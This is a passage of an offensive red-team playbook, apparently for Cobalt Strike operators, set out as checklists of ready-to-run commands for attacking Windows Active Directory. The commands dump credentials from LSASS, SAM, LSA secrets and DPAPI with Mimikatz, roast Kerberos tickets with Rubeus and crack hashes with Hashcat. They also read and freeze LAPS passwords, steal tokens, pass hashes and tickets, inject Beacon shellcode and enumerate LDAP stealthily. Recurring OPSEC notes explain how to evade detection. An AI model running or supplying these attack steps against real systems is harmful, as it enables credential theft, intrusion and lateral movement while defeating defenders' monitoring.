- [ ] Dump cached DPAPI master keys from LSASS

```powershell
mimikatz !sekurlsa::dpapi
```

- [ ] Decrypt the credential blob with the recovered master key

```powershell
mimikatz dpapi::cred /in:C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\<BLOB_FILE> /masterkey:<KEY>
```


#### OPSEC


- `sekurlsa::dpapi` opens a read handle to LSASS; generates event 4656.
- Requires SYSTEM privileges on the target host.


### 9.4 LSASS Memory


The Local Security Authority Subsystem Service (**LSASS**) caches credentials for users who have authenticated to the machine [T1003.001]. Each Security Support Provider (SSP) handles credentials differently within LSASS memory.


| SSP | Protocol | Credential Type Cached |
| --- | --- | --- |
| NTLM | NTLMv1 / NTLMv2 | NTLM hashes |
| Kerberos | Kerberos v5 | Tickets, encryption keys |
| Digest | LDAP / HTTP | Plaintext (if WDigest enabled) |
| Schannel | TLS / SSL | PKI credentials |
| CredSSP | RDP / Terminal Services | SSO credentials |


Cobalt Strike embeds Mimikatz. The `mimikatz` command runs arbitrary Mimikatz modules. The `!` prefix elevates to SYSTEM first; the `@` prefix impersonates Beacon's thread token (useful for remote operations like DCSync). Since CS 4.8, commands can be chained with semicolons.


#### 9.4.1 Dumping NTLM Hashes


The `sekurlsa::logonpasswords` module (alias: `logonpasswords`) extracts NTLM hashes for all recently authenticated users. Plaintext passwords via WDigest are disabled by default on Windows 10+.


- [ ] Dump NTLM hashes from LSASS (requires SYSTEM)

```powershell
mimikatz !sekurlsa::logonpasswords
```

- [ ] Crack NTLM hashes offline (mode 1000)

```bash
hashcat -a 0 -m 1000 ntlm.hash wordlist.txt -r rules/dive.rule
```


#### 9.4.2 Dumping Kerberos Encryption Keys


The `sekurlsa::ekeys` module dumps AES256, AES128, and RC4 keys for logged-on users. Using Kerberos keys instead of NTLM hashes blends better into normal authentication traffic.


- [ ] Dump Kerberos encryption keys (requires SYSTEM)

```powershell
mimikatz !sekurlsa::ekeys
```

- [ ] Crack AES256 keys offline (mode 28900, format `$krb5db$18$user$DOMAIN$hash`)

```bash
hashcat -a 0 -m 28900 aes256.hash wordlist.txt -r rules/dive.rule
```


Mimikatz incorrectly labels all hashes as `des_cbc_md4`. Identify types by length: 64 characters = AES256, 32 characters = AES128 or RC4. AES256 cracking is far slower than NTLM (approximately 1375 kH/s vs 140 GH/s on a 4070 GPU) because AES keys are salted.


#### OPSEC


- Both modules open a read handle to LSASS; logged via event 4656 and Sysmon event 10.
- The `GrantedAccess` mask `0x1010` (`PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ`) is a well-known indicator.
- Security drivers using `ObRegisterCallbacks` receive notifications when processes open handles to LSASS.
- Prefer Kerberos ticket extraction (section 9.8) over LSASS dumping when possible.


### 9.5 Security Account Manager


The **SAM** database stores NTLM hashes for local accounts only [T1003.002]. It lives across the `HKLM\SAM` and `HKLM\SYSTEM` registry hives. If a common local administrator password is reused across the environment, a single SAM dump enables widespread lateral movement.


#### Methodology


- [ ] Dump local account hashes from the SAM (requires SYSTEM)

```powershell
mimikatz !lsadump::sam
```


#### OPSEC


- Opens a handle to the SAM registry hive; generates detectable events.
- The local RID-500 Administrator is not the domain admin account and is often disabled, but check for password reuse across machines.


### 9.6 LSA Secrets


**LSA Secrets** is protected storage used by the Local Security Authority [T1003.004]. Common contents include service account passwords, the machine account password (`$MACHINE.ACC`), and EFS encryption keys. Secrets are stored in `HKLM\Security\Policy\Secrets`, encrypted with a key from `HKLM\Security\Policy`.


#### Methodology


- [ ] Dump and decrypt LSA secrets (requires SYSTEM)

```powershell
mimikatz !lsadump::secrets
```


#### OPSEC


- Opens a handle to the SECURITY registry hive; logged and detectable.


### 9.7 Cached Domain Credentials


Windows caches domain logon credentials locally so users can authenticate when the DC is unreachable [T1003.005]. The number of cached logons is controlled by `CachedLogonCount` in `HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon` (default: 10). Cached credentials are stored as **MS-Cache v2** (DCC2) hashes, which cannot be used for pass-the-hash; they must be cracked offline.


#### Methodology


- [ ] Extract cached domain credentials (requires SYSTEM)

```powershell
mimikatz !lsadump::cache
```

- [ ] Note the iteration count from output (default 10240), then crack with Hashcat mode 2100

```bash
hashcat -a 0 -m 2100 dcc2.hash wordlist.txt -r rules/dive.rule
```


The Hashcat format is `$DCC2$<iterations>#<username>#<hash>`. DCC2 is extremely slow to crack compared to NTLM (approximately 1085 kH/s on a 4070).


#### OPSEC


- Opens a handle to the SECURITY registry hive.


### 9.8 Kerberos Ticket Extraction


With elevated access, an attacker can extract Kerberos TGTs and service tickets cached in memory for all logon sessions on the machine. This uses LSA APIs (`LsaCallAuthenticationPackage`) rather than reading LSASS memory directly, avoiding the suspicious handle that Mimikatz's `sekurlsa` modules produce.


| Rubeus Command | Purpose |
| --- | --- |
| `triage` | List all logon sessions and their cached tickets |
| `dump` | Extract ticket(s) as base64-encoded kirbi blobs |
| `describe` | Show ticket metadata (start, end, renew times) |
| `renew` | Renew a TGT before expiry (up to RenewTill date) |


#### Methodology


- [ ] List all cached tickets across logon sessions (requires elevation)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe triage
```

- [ ] Dump a specific user's TGT by LUID

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe dump /luid:0x<LUID> /service:krbtgt /nowrap
```

- [ ] Inspect ticket lifetime and renewal window

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe describe /ticket:<BASE64_TICKET>
```

- [ ] Renew a TGT before expiry (valid up to 7 days from original issue by default)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe renew /ticket:<BASE64_TICKET> /nowrap
```


Tickets with `krbtgt` as the service name are TGTs; all others are service tickets. TGTs default to a 10-hour lifetime and can be renewed for up to 7 days from the original `StartTime`.


#### 9.8.1 Kerberos BOFs


RalfHacker's Kerberos BOFs provide Beacon Object File alternatives to Rubeus, avoiding `execute-assembly` and .NET loading. The Aggressor scripts add commands like `krb_triage` and `krb_dump`.


- [ ] Triage tickets via BOF

```powershell
krb_triage
```

- [ ] Dump a user's TGT via BOF

```powershell
krb_dump /user:<USERNAME> /service:krbtgt
```


#### OPSEC


- Ticket extraction via LSA APIs does not open a handle to LSASS and is not logged via kernel callbacks; significantly stealthier than `sekurlsa` modules.
- Tickets have limited lifetimes; hashes remain valid until the password changes.
- Must be in a high-integrity session to triage and dump tickets from other users' logon sessions.


### 9.9 Kerberoasting


**Kerberoasting** [T1558.003] targets domain accounts with SPNs set. An attacker requests TGS tickets for those SPNs, then cracks the encrypted portion offline to recover the service account password. This is not viable against computer accounts (128-character auto-rotated passwords); it targets human-created service accounts with weak passwords.


#### Methodology


- [ ] Enumerate all kerberoastable accounts (LDAP query to identify targets before roasting)

```powershell
execute-assembly C:\Tools\ADSearch\ADSearch\bin\Release\ADSearch.exe -s "(&(samAccountType=805306368)(servicePrincipalName=*)(!samAccountName=krbtgt)(!(UserAccountControl:1.2.840.113556.1.4.803:=2)))" --attributes cn,samaccountname,serviceprincipalname
```

- [ ] Roast a specific SPN (targeted approach)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /spn:<SPN> /simple /nowrap
```

- [ ] Or roast all non-default SPNs at once (noisier)

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe kerberoast /format:hashcat /simple
```

- [ ] Crack RC4 TGS hashes with Hashcat mode 13100

```bash
hashcat -a 0 -m 13100 tgs.hash wordlist.txt -r rules/dive.rule
```


#### OPSEC


- Each TGS-REP generates a 4769 event; a single user requesting many tickets in a short window is suspicious.
- Rubeus requests RC4-encrypted tickets by default; modern environments use AES, making RC4 requests anomalous.
- Defenders may deploy honeypot SPNs backed by no real service; any TGS request for them is a high-fidelity alert. Enumerate and triage targets first rather than blindly roasting every SPN.


### 9.10 AS-REP Roasting


**AS-REP Roasting** [T1558.004] targets accounts with Kerberos preauthentication disabled. Without preauthentication, an attacker sends AS-REQs without a valid encrypted timestamp and the KDC responds with an AS-REP containing a blob encrypted with the target account's key. This blob can be cracked offline to recover the plaintext password.


#### Methodology


- [ ] Enumerate and roast all accounts with preauthentication disabled

```powershell
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asreproast /format:hashcat /nowrap
```

- [ ] Crack RC4 AS-REP hashes with Hashcat mode 18200

```bash
hashcat -a 0 -m 18200 asrep.hash wordlist.txt -r rules/dive.rule
```


Use `/format:hashcat` to output in Hashcat format (Rubeus defaults to John the Ripper format).


#### OPSEC


- Each AS-REP generates a 4768 event; multiple AS-REQs from a single user in rapid succession should trigger investigation.
- Rubeus requests RC4-encrypted tickets by default; modern Windows environments prefer AES, making RC4 requests stand out.


### 9.11 Password Cracking


**Hashcat** is the primary tool for cracking extracted hashes offline. Selecting the right attack mode, hash type, and strategy dramatically affects success rate and time to crack.


| Hash Type | Hashcat Mode | Source | Relative Speed |
| --- | --- | --- | --- |
| NTLM | `1000` | LSASS / SAM | Very fast (140 GH/s) |
| AES256 (Kerberos) | `28900` | `sekurlsa::ekeys` | Slow (1375 kH/s) |
| MS-Cache v2 (DCC2) | `2100` | `lsadump::cache` | Slow (1085 kH/s) |
| Kerberoast (RC4) | `13100` | TGS-REP | Moderate |
| AS-REP (RC4) | `18200` | AS-REP | Moderate |


#### 9.11.1 Wordlist + Rules


A dictionary attack tries each candidate from a wordlist. Rules extend base words using common human patterns: case toggling, character substitution, and appending digits or symbols.


- [ ] Basic wordlist attack

```bash
hashcat -a 0 -m 1000 ntlm.hash wordlist.txt
```

- [ ] Wordlist with rule file (e.g., append year)

```bash
hashcat -a 0 -m 1000 ntlm.hash wordlist.txt -r rules/dive.rule
```


#### 9.11.2 Mask Attacks


Mask attacks target specific password patterns (e.g., uppercase + lowercase + digit) without brute-forcing the full keyspace. Custom charsets combine multiple character classes in a single position.


| Placeholder | Charset |
| --- | --- |
| `?l` | Lowercase a-z |
| `?u` | Uppercase A-Z |
| `?d` | Digits 0-9 |
| `?s` | Special characters |
| `?a` | All printable |
| `?1` - `?4` | Custom charsets |


- [ ] Mask attack (e.g., `Password1` pattern)

```bash
hashcat -a 3 -m 1000 ntlm.hash ?u?l?l?l?l?l?l?l?d
```

- [ ] Custom charset for last position (digit or special)

```bash
hashcat -a 3 -m 1000 ntlm.hash -1 ?d?s ?u?l?l?l?l?l?l?l?1
```

- [ ] Use a mask file for multiple lengths

```bash
hashcat -a 3 -m 1000 ntlm.hash masks/example.hcmask
```


#### 9.11.3 Hybrid and Combinator Attacks


Hybrid mode 6 appends a mask to each dictionary word; mode 7 prepends. The combinator attack (mode 1) joins words from two dictionaries, with optional per-side rules via `-j` and `-k`.


- [ ] Hybrid wordlist + mask (append 4 digits)

```bash
hashcat -a 6 -m 1000 ntlm.hash wordlist.txt ?d?d?d?d
```

- [ ] Hybrid mask + wordlist (prepend 4 digits)

```bash
hashcat -a 7 -m 1000 ntlm.hash ?d?d?d?d wordlist.txt
```

- [ ] Combinator with per-side rules

```bash
hashcat -a 1 -m 1000 ntlm.hash list1.txt list2.txt -j '$-' -k '$!'
```


#### 9.11.4 Key-Walk Generation


The `kwprocessor` utility generates key-walk passwords based on adjacent keyboard keys (e.g., `qwerty`, `1q2w3e4r`). These look random but are predictable. The output wordlist can be used in any Hashcat dictionary attack.


- [ ] Generate a key-walk wordlist

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o keywalk.txt
```


### 9.12 LAPS


The **Local Administrator Password Solution** (LAPS) manages unique, randomly generated passwords for local admin accounts across domain-joined machines. Passwords are stored in the `ms-Mcs-AdmPwd` attribute on computer objects in AD, readable only by delegated principals.


| Component | Description |
| --- | --- |
| `ms-Mcs-AdmPwd` | Stores the plaintext password (DACL-protected, default: Domain Admins only) |
| `ms-Mcs-AdmPwdExpirationTime` | Password expiry timestamp (readable by any domain user) |
| `AdmPwd.dll` | LAPS client installed on managed machines |
| `PasswordAgeDays` | Rotation interval configured via GPO (e.g., 30 days) |


#### Methodology


- [ ] Check if LAPS client is installed on the current machine

```powershell
ls C:\Program Files\LAPS\CSE
```

- [ ] Find GPOs related to LAPS

```powershell
powershell Get-DomainGPO | ? { $_.DisplayName -like "*laps*" } | select DisplayName, Name, GPCFileSysPath | fl
```

- [ ] Identify computers managed by LAPS (non-null expiration)

```powershell
powershell Get-DomainComputer | ? { $_."ms-Mcs-AdmPwdExpirationTime" -ne $null } | select dnsHostName
```

- [ ] Find who can read `ms-Mcs-AdmPwd` via DACL enumeration

```powershell
powershell Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ? { $_.ObjectAceType -eq "ms-Mcs-AdmPwd" -and $_.ActiveDirectoryRights -match "ReadProperty" } | select ObjectDn, SecurityIdentifier
```

- [ ] Use LAPSToolkit to find delegated groups

```powershell
powershell-import C:\Tools\LAPSToolkit\LAPSToolkit.ps1
powershell Find-LAPSDelegatedGroups
```

- [ ] Read the LAPS password (requires delegated read access)

```powershell
powershell Get-DomainComputer -Identity <COMPUTER> -Properties ms-Mcs-AdmPwd
```

- [ ] Use the recovered password

```powershell
make_token .\LapsAdmin <PASSWORD>
```


#### 9.12.1 Password Expiration Abuse


If `PwdExpirationProtectionEnabled` is not configured (disabled by default), an attacker with write access to `ms-Mcs-AdmPwdExpirationTime` can push the expiry far into the future, preventing automatic rotation. Every computer object has delegated write access to its own expiration field, so this must be run as SYSTEM on the target.


- [ ] Check current expiration

```powershell
powershell Get-DomainComputer -Identity <COMPUTER> -Properties ms-Mcs-AdmPwd, ms-Mcs-AdmPwdExpirationTime
```

- [ ] Push expiration 10 years into the future (run as SYSTEM on the target)

```powershell
powershell Set-DomainObject -Identity <COMPUTER> -Set @{'ms-Mcs-AdmPwdExpirationTime' = '136257686710000000'} -Verbose
```


#### OPSEC


- The modified expiration date is visible to admins and a manual password reset restores it.
- If expiration protection is enabled, setting the date beyond the policy window triggers an immediate password reset.


## 10. User Impersonation


User Impersonation ([T1550](https://attack.mitre.org/techniques/T1550/)) covers techniques for using credential material obtained during Credential Access to assume another user's identity. Once an adversary holds plaintext passwords, NTLM hashes, AES keys, or Kerberos tickets, they must apply that material to authenticate as the target user.


### 10.1 Logon Sessions and Access Tokens


Every successful authentication creates a **logon session** tracked by the Local Security Authority (LSA). The LSA then builds an **access token** that Windows checks whenever a process touches a securable object. Understanding both structures is critical to knowing what impersonation actually modifies.


| Logon Session Field | Description |
| --- | --- |
| LUID | Unique Logon Identifier for this session |
| SID | Security Identifier of the authenticated user |
| Auth Package | Package that performed authentication (e.g., Kerberos, NTLM) |
| Logon Server | Domain controller that validated the credentials |
| UPN | User Principal Name and DNS domain |


| Access Token Field | Description |
| --- | --- |
| Token ID | Unique identifier for this token instance |
| Authentication ID | LUID of the parent logon session |
| Token Type | Primary (assigned to process) or Impersonation (thread-level) |
| User SID | SID of the token owner |
| Group SIDs | Domain and local group memberships |
| Privileges | User right assignments (e.g., SeDebugPrivilege) |
| Integrity Level | Low, Medium, High, or System |


Every process receives a copy of the primary access token from its logon session. A thread can impersonate a different token, letting it act under a separate identity. LSASS caches credentials (plaintext, NTLM/AES hashes, Kerberos tickets) per logon session and uses them when a process accesses a network resource.


### 10.2 Make Token


The `make_token` command creates a new access token from plaintext credentials using the `LogonUserA` API with `LOGON32_LOGON_NEW_CREDENTIALS` logon type, then impersonates it via `ImpersonateLoggedOnUser`. The resulting token clones the caller's local identity but uses the supplied credentials for outbound network connections. No elevated privileges are required.


#### Methodology


- [ ] Create a token with plaintext credentials

```bash
make_token DOMAIN\user Password123
```

- [ ] Verify network access to a remote resource

```bash
ls \\target\c$
```

- [ ] Drop impersonation when finished

```bash
rev2self
```


#### OPSEC


- Generates Event ID **4624** with LogonType **9** (`LOGON32_LOGON_NEW_CREDENTIALS`) — same as `runas /netonly`, making it hard to distinguish from legitimate use.
- Only affects network authentication — local actions still run under the original token, so `whoami` returns the original user.


### 10.3 Token Theft


**Token theft** (`steal_token`) duplicates the primary access token from a process owned by another user and impersonates it. This requires a high-integrity session because you must open a handle to another user's process.


| API Call | Purpose |
| --- | --- |
| `OpenProcess` | Obtain handle to target process |
| `OpenProcessToken` | Obtain handle to its primary token |
| `DuplicateToken` | Duplicate primary token as an impersonation token |
| `ImpersonateLoggedOnUser` | Apply the duplicated token to current thread |


#### Methodology


- [ ] Identify a target process owned by the desired user

```bash
ps
```

- [ ] Steal the process token

```bash
steal_token <PID>
```

- [ ] Use the impersonated identity for network or local access

```bash
ls \\target\c$
```

- [ ] Drop impersonation when finished

```bash
rev2self
```


#### OPSEC


- Opens a handle to the target process and its token — repeated handle operations increase detection surface.
- If the user closes the process, the stolen token becomes unusable (unless stored in the token store).


### 10.4 Token Store


The **token store** holds a persistent reference to stolen tokens, preventing Windows from disposing of the logon session even if the source process terminates. Tokens are reference-counted by the kernel, so an active handle keeps them alive. Each Beacon has its own store — tokens cannot transfer between Beacons.


| Command | Purpose |
| --- | --- |
| `token-store steal ` | Steal a token and add it to the store |
| `token-store show` | List all tokens in the store |
| `token-store use ` | Impersonate a stored token |
| `token-store remove ` | Remove a single token from the store |
| `token-store remove-all` | Flush the entire store |


#### Methodology


- [ ] Steal a token directly into the store

```bash
token-store steal <PID>
```

- [ ] List stored tokens

```bash
token-store show
```

- [ ] Impersonate a stored token by ID

```bash
token-store use 0
```

- [ ] Drop impersonation (token remains in store)

```bash
rev2self
```

- [ ] Remove a token when no longer needed

```bash
token-store remove 0
```


#### OPSEC


- Fewer repeated handle operations compared to calling `steal_token` multiple times — steal once, reuse from store.
- Maintains an open handle to the duplicated token for the lifetime of the Beacon, which may appear in handle auditing.


### 10.5 Pass the Hash


**Pass the Hash** ([T1550.002](https://attack.mitre.org/techniques/T1550/002/)) authenticates using an NTLM hash without knowing the plaintext password. Beacon's built-in `pth` command wraps Mimikatz `sekurlsa::pth`, which starts a new logon session, patches the NTLM hash into its credential cache, then uses a named pipe trick for automatic impersonation. Requires elevated privileges.


Microsoft is actively deprecating NTLM. Kerberos is the default authentication protocol, so NTLM traffic is increasingly anomalous and may be restricted in hardened environments. Prefer Pass the Ticket (section 10.7) when possible.


#### Methodology


- [ ] Use the built-in `pth` command (may be blocked by Defender)

```bash
pth DOMAIN\user [ntlm-hash]
```

- [ ] Alternative: run `sekurlsa::pth` manually to spawn a process, then steal its token: Steal the token from the spawned process (use PID from output)

```bash
mimikatz sekurlsa::pth /user:[user] /domain:[DOMAIN] /ntlm:[ntlm-hash] /run:%COMSPEC%
```


```bash
steal_token <PID>
```



   Verify access to the target:
    ```bash
ls \\target\c$
```

   Clean up — drop token and kill the spawned process:
    ```bash
rev2self
```


- [ ] Terminate the sacrificial process

```bash
kill <PID>
```





#### OPSEC


- R/W handle to LSASS with access mask `0x1038` (PROCESS_VM_WRITE + PROCESS_VM_READ + PROCESS_VM_OPERATION + PROCESS_QUERY_LIMITED_INFORMATION) — detected by handle auditing rules.
- Named pipe pattern `echo  > \\.\pipe\` in command-line logs is a known indicator.
- Blocked by LSASS PPL since it requires patching LSASS memory.
- NTLM authentication is increasingly anomalous — prefer Kerberos-based techniques.


### 10.6 Overpass the Hash


**Overpass the Hash** requests a Kerberos TGT using a user's NTLM or AES hash via Rubeus `asktgt`. Elevated privileges are needed to extract hashes, but requesting the ticket itself does not require elevation. The resulting TGT is then used via Pass the Ticket.


#### Methodology


- [ ] Request a TGT with the user's AES256 key (preferred over NTLM)

```bash
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe asktgt /user:[user] /aes256:[aes256-key] /domain:DEV /opsec /nowrap
```

- [ ] Inject the resulting TGT via Pass the Ticket (see section 10.7).


#### OPSEC


- Using an NTLM hash returns RC4-encrypted tickets (etype `0x17`) — this is a legacy encryption type and stands out in Event ID **4768** logs.
- Always use AES256 keys (etype `0x12`) to blend with normal Kerberos traffic.
- Without `/domain:NETBIOS`, Rubeus sends the FQDN as the realm name — legitimate clients send the NetBIOS name. Use `/domain:DEV` to match.
- Without `/opsec`, ticket options are `0x40800010` instead of the normal `0x40810010` — the `/opsec` flag corrects this.
- Rubeus generates Kerberos traffic from a non-LSASS process — detectable via process-level network monitoring. Mimikatz avoids this but writes to LSASS. Pick your poison.


### 10.7 Pass the Ticket


**Pass the Ticket** ([T1550.003](https://attack.mitre.org/techniques/T1550/003/)) injects a Kerberos ticket into a logon session's credential cache. Unlike PtH, this uses native Windows APIs rather than patching LSASS, making it stealthier and unaffected by PPL. Kerberos authentication is the default and does not trigger NTLM restriction policies.


A logon session can hold only one TGT. Injecting a ticket into an existing session overwrites the user's real TGT, breaking their authentication. The correct approach is to create a sacrificial logon session first.


#### Methodology


- [ ] Create a sacrificial logon session with `make_token` (password can be fake)

```bash
make_token DOMAIN\targetuser [password]
```

- [ ] Save the base64 ticket from Rubeus to a `.kirbi` file (on the CS client machine)

```powershell
$ticket = "doIFo[...snip...]kNPTQ=="
[IO.File]::WriteAllBytes("C:\Users\[user]\Desktop\target.kirbi", [Convert]::FromBase64String($ticket))
```

- [ ] Inject the ticket into the current (sacrificial) session

```bash
kerberos_ticket_use C:\Users\[user]\Desktop\target.kirbi
```

- [ ] Verify Kerberos access

```bash
ls \\target\c$
```

- [ ] Clean up — purge tickets and drop session: Drop impersonation

```bash
kerberos_ticket_purge
```


```bash
rev2self
```





#### 10.7.1 Alternative: Rubeus createnetonly + ptt


Rubeus can create the sacrificial session and inject the ticket without Beacon's `make_token`. This spawns a hidden process in a new logon session, returns the PID and LUID, then injects the ticket into that LUID.


- [ ] Create a sacrificial process with realistic credentials

```bash
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe /domain:[DOMAIN] /username:targetuser /password:[password]
```

- [ ] Inject ticket into the new LUID

```bash
execute-assembly C:\Tools\Rubeus\Rubeus\bin\Release\Rubeus.exe ptt /luid:0x132ef34 /ticket:<base64_ticket>
```

- [ ] Steal the token from the sacrificial process

```bash
steal_token <PID>
```

- [ ] Clean up — drop token and kill process: Terminate the sacrificial process

```bash
rev2self
```


```bash
kill <PID>
```





#### 10.7.2 The getuid Confusion


After `steal_token` on a `createnetonly` process, `getuid` returns the user who spawned the process, not the user whose ticket was injected. This is because `getuid` reads the primary access token, which is unaffected by credential material patched into the logon session. The Kerberos ticket determines network identity; the token determines the reported username.


#### OPSEC


- Default `createnetonly` uses random username/domain/password — this appears in the Event ID **4624** logon event. Supply realistic values via `/domain`, `/username`, and `/password`.
- Rubeus `ptt` can also accept a path to a `.kirbi` on the target machine's disk, not just base64.
- Creating a new logon session requires elevated privileges.


### 10.8 Process Injection


**Process injection** ([T1055](https://attack.mitre.org/techniques/T1055/)) injects Beacon shellcode into a process owned by another user. The resulting Beacon session runs in that process's address space under its owner's security context. This is a blunt approach compared to token-based techniques but produces a fully independent session.


| Command | Purpose |
| --- | --- |
| `inject   ` | Inject a full Beacon payload into a process |
| `shinject   ` | Inject arbitrary shellcode from a local binary file |


#### Methodology


- [ ] Identify a target process owned by the desired user

```bash
ps
```

- [ ] Inject Beacon shellcode into the process

```bash
inject <PID> x64 <listener>
```

- [ ] For P2P listeners, Beacon auto-connects to the child session.


#### OPSEC


- Requires a handle with write access to the target process memory — high-integrity needed for cross-user injection.
- If the user closes the process, the Beacon session dies. Injected shellcode uses `ExitThread`, so exiting the Beacon does not kill the host process.
- Cross-process memory allocation and write operations are high-fidelity detection signals for EDR.
- Extracting credentials (hashes or tickets) and using PtH/PtT is more durable than relying on a single injected process.


## 11. Discovery


**Discovery** (MITRE TA0007) is where an adversary enumerates the environment after gaining access. It feeds directly into lateral movement by identifying systems, privileges, misconfigurations, and attack paths. Most domain enumeration relies on **LDAP** (TCP 389/636) or **ADWS** (Active Directory Web Services), both queryable by any authenticated domain user.


### 11.1 BloodHound and Data Collection


**BloodHound** (by SpecterOps) maps attack paths across Active Directory and Entra ID. The Community Edition targets offensive use; the Enterprise Edition targets defense. BloodHound CE runs in Docker via `BH-CLI` and is accessible at `http://localhost:8080`.


Default collectors (**SharpHound**, **AzureHound**, **BloodHound.py**) are heavily signatured. Their hardcoded queries, session enumeration traffic, and bulk data retrieval trigger alerts from most mature security teams. The alternative is manual data collection with `ldapsearch` or `pyldapsearch`, then parsing the output with **BOFHound** into BloodHound-compatible JSON.


| Collector | Protocol | Risk Level |
| --- | --- | --- |
| `SharpHound` | LDAP + SMB + RPC | High — signatured queries, session enum traffic |
| `AzureHound` | MS Graph API | Medium — cloud-side logging |
| `BloodHound.py` | LDAP + RPC | High — same query patterns as SharpHound |
| `ldapsearch` BOF + BOFHound | LDAP only | Low — custom queries, no session enum |


#### OPSEC


- LDAP queries are logged client-side via the **LDAP Client ETW provider** and server-side via performance events.
- Running default collectors against a mature SOC will almost certainly generate alerts. Use targeted, manual LDAP queries instead.
- Build your BloodHound dataset incrementally over days or weeks rather than pulling everything at once.


### 11.2 LDAP Enumeration


LDAP requires a session with a domain controller before submitting queries. Sessions authenticate via the caller's domain context or explicit credentials. Every AD object has an `objectClass` that defines its available attributes.


| objectClass | Description |
| --- | --- |
| `computer` | Computer account in the domain |
| `domain` | Domain information container |
| `group` | Security principal list for resource access |
| `user` | User account information |
| `groupPolicyContainer` | Group Policy Object container |
| `organizationalUnit` | OU for organizing accounts and objects |
| `trustedDomain` | Domain trust relationship |


Computer accounts inherit the `person`, `organizationalPerson`, and `user` object classes. Searching for `person` or `user` objects returns computers as well. Use `sAMAccountType` for precise filtering.


| sAMAccountType | Decimal Value | Object |
| --- | --- | --- |
| `SAM_NORMAL_USER_ACCOUNT` | 805306368 | User accounts |
| `SAM_MACHINE_ACCOUNT` | 805306369 | Computer accounts |
| `SAM_GROUP_OBJECT` | 268435456 | Domain local groups |


#### 11.2.1 LDAP Filter Syntax


Filters use prefix notation: operators (`&`, `|`, `!`) appear at the beginning of each grouping. Use the `--attributes` parameter to limit returned fields and reduce query time.


| Operator | Syntax | Purpose |
| --- | --- | --- |
| AND | `(&(a)(b))` | Both conditions must match |
| OR | `(\|(a)(b))` | Either condition matches |
| NOT | `(!(a))` | Exclude matching objects |


#### Methodology


- [ ] Enumerate all user accounts

```bash
beacon> ldapsearch (samAccountType=805306368)
```

- [ ] Find users with `adminCount=1` (excluding krbtgt)

```bash
beacon> ldapsearch (&(samAccountType=805306368)(adminCount=1)(!(name=krbtgt)))
```

- [ ] Search by description or username pattern

```bash
beacon> ldapsearch (&(samAccountType=805306368)(|(description=*admin*)(samaccountname=*adm*)))
```

- [ ] Return only specific attributes

```bash
beacon> ldapsearch (&(samAccountType=805306368)(adminCount=1)) --attributes name,memberof
```

- [ ] Include security descriptors for ACL-based attack paths

```bash
beacon> ldapsearch (&(samAccountType=805306368)(adminCount=1)) --attributes name,memberof,ntsecuritydescriptor
```

- [ ] Return all attributes plus security descriptor

```bash
beacon> ldapsearch (samAccountType=805306368) --attributes *,ntsecuritydescriptor
```


#### 11.2.2 Bitwise and Chain Queries


LDAP supports bitwise operators via OIDs for querying flag-based attributes like `userAccountControl`.


| OID | Name | Use Case |
| --- | --- | --- |
| `1.2.840.113556.1.4.803` | LDAP_MATCHING_RULE_BIT_AND | Check if a specific UAC flag is set |
| `1.2.840.113556.1.4.804` | LDAP_MATCHING_RULE_BIT_OR | Check if any of several flags are set |
| `1.2.840.113556.1.4.1941` | LDAP_MATCHING_RULE_IN_CHAIN | Recursively unroll nested group membership |


- [ ] Find computers with unconstrained delegation (UAC flag 524288)

```bash
beacon> ldapsearch (&(samAccountType=805306369)(userAccountControl:1.2.840.113556.1.4.803:=524288)) --attributes samaccountname
```

- [ ] Recursively unroll nested group membership (e.g., Domain Admins)

```bash
beacon> ldapsearch "(memberof:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=[domain-component],DC=[tld])" --attributes samaccountname
```


#### OPSEC


Domain controllers track three query performance thresholds. All values are configurable per-organization, so no universal safe limits exist.


| Threshold | Trigger | Mitigation |
| --- | --- | --- |
| Expensive Search Results | Query returns more objects than the configured limit (e.g., `(objectClass=*)`) | Use targeted filters; avoid wildcard class queries |
| Search Time | Query runs longer than N milliseconds; worst with `*,ntsecuritydescriptor` | Request only essential attributes: `samaccounttype,distinguishedname,objectsid,ntsecuritydescriptor` |
| Inefficient Search Results | Returns <10% of visited objects above the threshold | Retrieve all objects of a type in one broad query rather than filtering for rare attributes |


- Inefficiency trap — a query for kerberoastable users visits every user but returns only those with SPNs. If fewer than 10% have SPNs, the query is flagged as inefficient.
- Workaround — pull all users with minimal attributes in a single query: `ldapsearch (samAccountType=805306368) --attributes samaccounttype,distinguishedname,objectsid,serviceprincipalname,useraccountcontrol,ntsecuritydescriptor`. This returns 100% of visited objects (efficient) and stays fast with limited attributes.
- Use indexed attributes where possible. Microsoft documents which directory attributes are indexed.


### 11.3 BOFHound and BloodHound Ingestion


**BOFHound** is a Python tool that parses raw `ldapsearch` BOF output from Cobalt Strike logs into BloodHound-compatible JSON files. These JSON files are uploaded through the BloodHound CE UI under Administration > File Ingest.


#### Methodology


- [ ] Collect domain, OU, GPO, user, computer, and group data via LDAP

```bash
beacon> ldapsearch (|(objectClass=domain)(objectClass=organizationalUnit)(objectClass=groupPolicyContainer)) --attributes *,ntsecuritydescriptor
beacon> ldapsearch (|(samAccountType=805306368)(samAccountType=805306369)(samAccountType=268435456)) --attributes *,ntsecuritydescriptor
```

- [ ] Copy team server logs to your analysis machine

```bash
scp -r [user]@[team-server-ip]:/opt/cobaltstrike/logs .
```

- [ ] Parse logs with BOFHound

```bash
bofhound -i logs/
```

